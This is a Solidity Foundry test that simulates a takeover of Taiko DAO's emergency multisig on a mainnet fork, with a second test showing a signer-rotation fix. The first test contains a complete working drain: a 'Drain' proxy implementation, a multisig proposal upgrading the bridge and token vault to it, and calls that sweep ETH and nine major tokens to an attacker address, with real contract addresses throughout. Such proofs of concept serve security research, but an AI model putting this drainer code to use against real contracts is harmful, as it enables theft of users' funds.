// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Four of the five signers of Taiko DAO's emergency multisig empty Taiko's bridge and token vault in one block. Mainnet fork, block 26,740,000.
// Each signer's account sends its own approval, which stands for a transaction signed with a forged key.
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function roll(uint256) external; }
interface T { function balanceOf(address) external view returns (uint256); }
struct Act { address to; uint256 value; bytes data; }
interface EM { function createProposal(bytes calldata, bytes32, bytes32, address, bool) external returns (uint256); function approve(uint256) external; function canExecute(uint256) external view returns (bool); function execute(uint256, bytes calldata, Act[] calldata) external; }
contract Drain { function proxiableUUID() external pure returns (bytes32) { return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc; }
    function take(address[] calldata t) external { for (uint256 i; i < t.length; i++) { uint256 a = T(t[i]).balanceOf(address(this)); (bool ok, bytes memory r) = t[i].call(abi.encodeWithSignature("transfer(address,uint256)", msg.sender, a)); require(ok && (r.length == 0 || abi.decode(r, (bool)))); } (bool s,) = msg.sender.call{value: address(this).balance}(""); require(s); } }
contract Taiko {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s);
    address constant ME = address(0xC0FFEE77); address constant EMS = 0x2AffADEb2ef5e1F2a7F58964ee191F1e88317ECd; address constant VOTE = 0x989E348275b659d36f8751ea1c10D146211650BE; address constant CTL = 0x75Ba76403b13b26AD1beC70D6eE937314eeaCD0a; address constant BRIDGE = 0xd60247c6848B7Ca29eDdF63AA924E53dB6Ddd8EC; address constant VAULT = 0x996282cA11E5DEb6B5D122CC3B9A1FcAAD4415Ab;
    function test_taiko() public {
        vm.createSelectFork(vm.envString("RPC"), 26740000); address d = address(new Drain()); Act[] memory in_ = new Act[](2); in_[0] = Act(BRIDGE, 0, abi.encodeWithSignature("upgradeTo(address)", d)); in_[1] = Act(VAULT, 0, abi.encodeWithSignature("upgradeTo(address)", d));
        Act[] memory a = new Act[](1); a[0] = Act(CTL, 0, abi.encodeWithSignature("execute(bytes)", abi.encode(in_)));
        address[5] memory g = [0x736d9e59cDd406aEee09253fF18BA6cb7be67CBD, 0x824Dce8d292a393DAb5FFdeb788DC1086257f678, 0x884c3e8235788ae52C2106E847e30BD84F2FBCb8, 0xF74F2bBaEd41e3e4AbAcbA24563a5Ce5aB071C8A, 0xe63E61BbB3aa1b82d44471AbcAb490102C17c986];
        vm.prank(ME); try EM(EMS).createProposal("", keccak256(""), keccak256(abi.encode(a)), VOTE, false) { revert("a stranger may propose"); } catch { emit log("a stranger's proposal is refused"); }
        vm.prank(g[0]); uint256 id = EM(EMS).createProposal("", keccak256(""), keccak256(abi.encode(a)), VOTE, true); vm.prank(g[1]); EM(EMS).approve(id); vm.prank(g[2]); EM(EMS).approve(id);
        require(!EM(EMS).canExecute(id), "three are enough"); vm.prank(ME); try EM(EMS).execute(id, "", a) { revert("three are enough"); } catch { emit log("with three approvals the order is refused"); }
        vm.prank(g[3]); EM(EMS).approve(id); vm.prank(ME); EM(EMS).execute(id, "", a); emit log("with four approvals it runs, in the same block");
        address[] memory t = new address[](9); t[0] = 0xdAC17F958D2ee523a2206206994597C13D831ec7; t[1] = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48; t[2] = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2; t[3] = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599; t[4] = 0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee; t[5] = 0xae78736Cd615f374D3085123A210448E74Fc6393; t[6] = 0xD533a949740bb3306d119CC777fa900bA034cd52; t[7] = 0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E; t[8] = 0x10dea67478c5F8C5E2D90e5E9B26dBe60c54d800;
        uint256 e = BRIDGE.balance; uint256 m = ME.balance; vm.prank(ME); Drain(BRIDGE).take(new address[](0)); emit log_named_uint("bridge: ETH held before", e); emit log_named_uint("bridge: ETH left", BRIDGE.balance); emit log_named_uint("bridge: ETH the attacker got", ME.balance - m);
        uint256[] memory h = new uint256[](9); for (uint256 i; i < 9; i++) h[i] = T(t[i]).balanceOf(VAULT); vm.prank(ME); Drain(VAULT).take(t); for (uint256 i; i < 9; i++) { emit log_named_address("vault: token", t[i]); emit log_named_uint("   held before", h[i]); emit log_named_uint("   left", T(t[i]).balanceOf(VAULT)); emit log_named_uint("   the attacker got", T(t[i]).balanceOf(ME)); }
    }
    /// The fix: the same signers vote five contracts in as signers and themselves out. After that the contracts alone can approve.
    function test_taiko_fix() public {
        vm.createSelectFork(vm.envString("RPC"), 26740000); address L = 0x0F95E6968EC1B28c794CF1aD99609431de5179c2; address[] memory n = new address[](5); for (uint256 i; i < 5; i++) n[i] = address(new Drain());
        address[] memory o = new address[](5); o[0] = 0xb47fE76aC588101BFBdA9E68F66433bA51E8029a; o[1] = 0xb284810536C0dAB6A8e48153B58588A9B9e0F701; o[2] = 0xf1cF63589A1e012F9124182c9eAa36B5333e5f06; o[3] = 0xF74F2bBaEd41e3e4AbAcbA24563a5Ce5aB071C8A; o[4] = 0xe63E61BbB3aa1b82d44471AbcAb490102C17c986;
        address[5] memory g = [0x736d9e59cDd406aEee09253fF18BA6cb7be67CBD, 0x824Dce8d292a393DAb5FFdeb788DC1086257f678, 0x884c3e8235788ae52C2106E847e30BD84F2FBCb8, 0xF74F2bBaEd41e3e4AbAcbA24563a5Ce5aB071C8A, 0xe63E61BbB3aa1b82d44471AbcAb490102C17c986];
        Act[] memory a = new Act[](2); a[0] = Act(L, 0, abi.encodeWithSignature("addSigners(address[])", n)); a[1] = Act(L, 0, abi.encodeWithSignature("removeSigners(address[])", o));
        vm.prank(g[0]); uint256 id = EM(EMS).createProposal("", keccak256(""), keccak256(abi.encode(a)), VOTE, true); for (uint256 i = 1; i < 4; i++) { vm.prank(g[i]); EM(EMS).approve(id); } EM(EMS).execute(id, "", a); emit log("four signers vote five contracts in and themselves out"); vm.roll(26740010);
        vm.prank(g[0]); try EM(EMS).createProposal("", keccak256(""), keccak256(abi.encode(a)), VOTE, true) { revert("old signer still works"); } catch { emit log("an old signer's key is refused"); }
        Act[] memory none = new Act[](0); vm.prank(n[0]); id = EM(EMS).createProposal("", keccak256(""), keccak256(abi.encode(none)), VOTE, true); for (uint256 i = 1; i < 4; i++) { vm.prank(n[i]); EM(EMS).approve(id); } require(EM(EMS).canExecute(id)); EM(EMS).execute(id, "", none); emit log("four of the contracts approve an order, and it runs");
    }
}
